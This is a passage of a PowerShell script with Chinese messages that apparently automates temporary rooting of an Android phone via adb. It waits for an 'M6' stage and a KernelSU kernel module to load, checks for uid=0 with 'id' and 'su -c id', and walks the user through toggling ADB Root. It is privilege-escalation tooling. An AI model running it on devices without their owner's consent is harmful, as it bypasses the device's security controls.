      "--attempts 4" + $common + "; } ) > " + $T + "/koznroot_m6.log 2>&1 </dev/null & echo STARTED"
$null = RunSh "pcroot_m6.sh" $m6

function StageOk {
    $r = Sh ("cat " + $O + "/root_stage.ok 2>/dev/null")
    if ($r -match "no devices|device offline") { Fail "设备掉线（M6 panic）。请等重启后重跑；若持续 panic 请对照 App 日志排查。" }
    return ($r.Trim() -ne "")
}
function KmodLoaded {
    $r = Sh "if [ -d /sys/module/kernelsu ] || grep -q '^kernelsu ' /proc/modules 2>/dev/null; then echo yes; fi"
    if ($r -match "no devices|device offline") { Fail "设备掉线（M6 panic）。请等重启后重跑。" }
    return ($r.Trim() -eq "yes")
}

$deadline = (Get-Date).AddSeconds($M6TimeoutSec); $done = $false; $modSeen = $false; $last = ""
while ((Get-Date) -lt $deadline) {
    if (StageOk) { $done = $true; break }
    if (-not $modSeen -and (KmodLoaded)) {
        $modSeen = $true; Log "kernelsu 模块已加载，等待 root_stage 完成 ..."
        for ($i = 0; $i -lt 5 -and -not (StageOk); $i++) { Start-Sleep -Milliseconds 500 }
        if (StageOk) { $done = $true; break }
    }
    $tail = (Sh ("tail -1 " + $T + "/koznroot_m6.log 2>/dev/null")).Trim()
    if ($tail -ne "" -and $tail -ne $last) { $last = $tail; Log ("m6: " + $tail) }
    Start-Sleep -Seconds 1
}

# ---------- 10. 校验 + 提示开启 KernelSU ADB Root ----------
Log "校验 root 结果（root_stage / 模块）..."
$okFile = Sh ("cat " + $O + "/root_stage.ok 2>/dev/null")
$modNow = Sh "if [ -d /sys/module/kernelsu ] || grep -q '^kernelsu ' /proc/modules 2>/dev/null; then echo MOD_OK; else echo MOD_NO; fi"
$stageOkNow = ($okFile -match "ROOT_STAGE_OK") -or ($okFile.Trim() -ne "")
$modOk = ($modNow -match "MOD_OK")
Write-Host "===== root_stage.ok ====="; Write-Host $okFile
Write-Host "===== 模块 ====="; Write-Host $modNow
if (-not ($stageOkNow -and $modOk)) {
    Warn ("M6/收尾未成功：root_stage.ok=" + $okFile + " module=" + $modNow)
    Write-Host (Sh ("tail -25 " + $T + "/koznroot_m6.log 2>/dev/null"))
    exit 1
}
Ok "KSU 模块已加载、root_stage 已完成"

$idTry = (Sh "id").Trim()
if ($idTry -match "uid=0") {
    Ok ("adb shell 已是 root：" + $idTry)
} else {
    Write-Host ""
    Write-Host "【最后一步：需要你在手机上操作一次】" -ForegroundColor Yellow
    Write-Host " 打开 KernelSU 管理器 → 找到 ADB Root 开关 → 先关闭、再打开（切换一次）。"
    Write-Host " 这一步让电脑端 adb shell 获得 root，脚本会自动等待（无需回车）。"
    Write-Host (" 最多等待 " + $WaitAdbRootSec + " 秒 ...") -ForegroundColor Cyan
    Write-Host ""
    $deadline = (Get-Date).AddSeconds($WaitAdbRootSec)
    $lastId = ""
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 3
        $idNow = ""
        try { $idNow = (Sh "id").Trim() } catch { }
        if ($idNow -match "uid=0") { $idTry = $idNow; break }
        if ($idNow -ne $lastId) { $lastId = $idNow; if ($idNow -ne "") { Log ("等待中，当前 shell: " + (($idNow -split " ")[0])) } }
    }
    if ($idTry -match "uid=0") { Ok ("ADB Root 已生效：" + $idTry) }
}
$suOut = Sh "timeout 8 su -c id 2>&1"
$suOk = ($suOut -match "uid=0") -or ($idTry -match "uid=0")
Write-Host "===== su -c id ====="; Write-Host $suOut
Write-Host "===== root_stage 日志末尾 ====="; Write-Host (Sh ("tail -20 " + $T + "/koznroot_stage.log 2>/dev/null"))
if (-not $suOk) {
    Warn "尚未拿到 shell root。请在 KernelSU 管理器里把 ADB Root 关→开后再检查（或重跑脚本）。"
    exit 2
}
Ok "临时 Root 完全就绪：shell / su 均可 root"
exit 0
